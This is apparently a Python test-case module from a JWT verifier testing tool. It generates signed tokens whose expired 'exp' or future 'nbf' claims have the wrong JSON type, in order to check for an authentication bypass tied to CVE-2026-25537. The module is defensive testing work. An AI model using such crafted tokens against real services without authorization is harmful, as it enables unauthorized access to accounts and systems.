"""Ataque: tipo JSON erroneo en claims temporales (CVE-2026-25537).

Cuando exp o nbf llegan con un tipo equivocado (texto en vez de numero), algunas
librerias marcan el claim como 'no parseable' y lo tratan como 'ausente',
saltandose la comprobacion. clpip firma tokens VALIDOS con exp/nbf de tipo
erroneo y valor que deberia bloquear el acceso, para ver si tu verificador los
rechaza de todos modos. Requiere firmante (--secret o --privkey).
"""

from __future__ import annotations

import time

from .base import Case, Context, register


@register("claim_types")
def generate(ctx: Context) -> list[Case]:
    if ctx.sign is None:
        return []

    now = int(time.time())
    base = dict(ctx.sample.payload)
    cases: list[Case] = []

    # exp expirado, pero con tipo erroneo: deberia rechazarse igual.
    exp_variants = {
        "string": str(now - 3600),
        "null": None,
        "array": [now - 3600],
        "bool": True,
    }
    for label, value in exp_variants.items():
        payload = dict(base)
        payload["exp"] = value
        token = ctx.sign({"typ": "JWT"}, payload)
        cases.append(Case(
            category="claim_types",
            name=f"claim_types/exp_{label}",
            token=token,
            description=f"exp caducado con tipo {label} (debe rechazarse)",
            cve="CVE-2026-25537",
        ))

    # nbf en el futuro (aun no valido), con tipo erroneo.
    nbf_variants = {"string": str(now + 3600), "null": None}
    for label, value in nbf_variants.items():
        payload = dict(base)
        payload["nbf"] = value
        payload["exp"] = now + 7200
        token = ctx.sign({"typ": "JWT"}, payload)
        cases.append(Case(
            category="claim_types",
            name=f"claim_types/nbf_{label}",
            token=token,
            description=f"nbf futuro con tipo {label} (debe rechazarse)",
            cve="CVE-2026-25537",
        ))
    return cases
